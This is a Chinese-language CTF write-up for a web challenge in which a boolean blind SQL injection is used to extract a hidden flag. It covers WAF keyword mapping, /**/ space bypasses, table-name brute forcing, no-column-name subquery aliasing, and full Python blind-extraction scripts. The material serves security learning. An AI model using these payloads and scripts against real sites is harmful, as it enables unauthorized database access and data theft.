---
title: 丹特丽安の书架（加护）
categories:
  - 2026极客
  - Web
tags:
  - SQL注入
  - 盲注
  - 无列名注入
  - 脚本
description: web 困难
abbrlink: b1e8d857
date: 2026-12-21 13:10:00
---

<!-- more -->

- 基础版本的过滤和注入点在 [《丹特丽安の书架》](/posts/966bed2/)；加护版在空格处理之外又叠了一层关键字/字面量拦截，主要多了「黑名单测绘」和「无列名注入」两步

## 1. 信息收集与过滤表现

- 单引号闭合，注释用 `#`：

```sql
1' and '1'='1'#
```

  返回 HIT，注入成立；`and '1'='2'#` 返回 MISS

- `substr` 直接写进语句仍然失败，`like` 模糊匹配可以用
- `select database()` 被拦截，把空格换成内联注释 `/**/` 后能绕过：

```sql
1' and (select/**/database())like's%'#
```

- 和基础版一样，空格会被处理掉，需要空格的地方统一用 `/**/` 隔开

## 2. 黑名单测绘

- 写盲注脚本先跑出库名 `syclover`，接着跑表名时发现没有任何输出：不是脚本错了，而是查询里带了命中的关键字
- 用字面量做探针逐个测黑名单：

```sql
1' and "information_schema" like'%'#
```

  - 返回 MISS
  - 只改掉一个字母，例如 `"information_schemb" like'%'#`，返回 HIT
  - 说明 WAF 是在字面量层面匹配关键字的，用这种方式可以测绘出哪些词被拦

- 这轮测出来被拦的是 `information_schema`
- 试过几种绕过：
  - 大小写变形
  - 内联注释拆分：`'informa'/**/'tion_schema'` 这种字符串拼接可以绕过字面量拦截，但只能出现在字符串表达式的上下文
  - 题目要求 `FROM` 后面直接给表名标识符，不能接一个拼接表达式；要把拼接结果当表名用需要动态 SQL（`PREPARE` / `EXECUTE`），这里禁用了多语句，走不通，而且靶场对空格分隔的字符串字面量也做了拦截
- 换系统库查表名也不行：
  - `mysql.innodb_table_stats`
  - `sys.schema_table_statistics`

  均提示无权限查询

- 只能退回常用表名爆破

## 3. 爆破表名

- 已知库名 `syclover`，用 `count(*)` 判断表是否存在：表存在时 `count(*)>=0` 恒为真返回 HIT，表不存在时 SQL 报错返回 MISS

```python
import requests
import urllib3

urllib3.disable_warnings()

URL = "https://<challenge-host>/"


def req(payload):
    return requests.get(
        URL,
        params={"id": payload},
        timeout=5,
        verify=False
    ).text


def is_true(payload):
    return 'content="HIT"' in req(payload)


wordlist = """
security users emails uagents referers flag flags ctf ctfplus syclover
books book library catalog catalogue shelf shelves volumes archive archives
collection notes note data info secret secrets admin member members
user account accounts article articles news message messages comment comments
test demo sample web challenge target key answer result score
dantalian mystica bibliotheca geek 2026 syclover2026 geek2026
book_flag flag_table user_flag admin_flag secret_flag hidden_flag
""".split()

for word in wordlist:
    payload = f"1' and (select/**/count(*)/**/from/**/syclover.{word})>=0#"
    if is_true(payload):
        print(word)
```

```text
security
```

## 4. 无列名注入定位 flag

- `information_schema` 被拦，拿不到列名；MySQL 支持把子查询当临时表，按位置重新给列起别名
- 页面只展示 5 本书，`limit 5,1` 取第 6 行（下标从 0 开始），也就是隐藏的那条记录
- 表有 5 列，依次起别名 `a,b,c,d,e`，用 `locate` 判断哪一列包含 `{`（`0x7b` 是 `{` 的十六进制）：

```sql
1' and locate(0x7b, (
    select e
    from (select * from security) t(a,b,c,d,e)
    limit 5,1
)) > 0#
```

- 实测第 5 列 `e` 命中；如果没命中就换 `a`、`b`、`c`、`d` 继续试
- 确定行和列后，直接对这一列做前缀盲注即可

## 5. 盲注脚本

- `like binary` 中间用空格写会被拦截；脚本里用 `like/**/binary` 绕过，也可以把 `binary` 放到前面（`binary e like ...`）或换成 `ascii` / `ord` 比较
- `esc` 处理 `like` 里的通配符：`!`、`_`、`%` 都用 `!` 转义，配合 `escape '!'`
- 无列名子查询：`(select * from security)t(a,b,c,d,e)`，取第 6 行第 5 列 `e`

```python
import requests
import string
import urllib3

urllib3.disable_warnings()

URL = "https://<challenge-host>/"
PARAM = "id"


def req(payload):
    return requests.get(
        URL,
        params={PARAM: payload},
        timeout=5,
        verify=False
    ).text


def is_true(payload):
    return 'content="HIT"' in req(payload)


def esc(s):
    return (
        s.replace("!", "!!")
        .replace("_", "!_")
        .replace("%", "!%")
    )


name = ""
chars = (
    string.ascii_lowercase
    + string.ascii_uppercase
    + string.digits
    + "!@#$%^&*()-+{}"
)

while True:
    for c in chars:
        pattern = esc(name + c) + "%"
        payload = (
            "1' and (select/**/e/**/from"
            "(select/**/*/**/from/**/security)t(a,b,c,d,e)"
            f"limit/**/5,1) like/**/binary '{pattern}' escape '!'#"
        )
        if is_true(payload):
            name += c
            print("[+]", name)
            break
    else:
        break

print(name)
```

- 跑出 flag：

```text
SYC{a496d0a0-ebfe-415a-8dbd-8846e5feb269}
```

![盲注脚本跑出 flag](01-blind-flag.png)

拿到 flag

`SYC{a496d0a0-ebfe-415a-8dbd-8846e5feb269}`
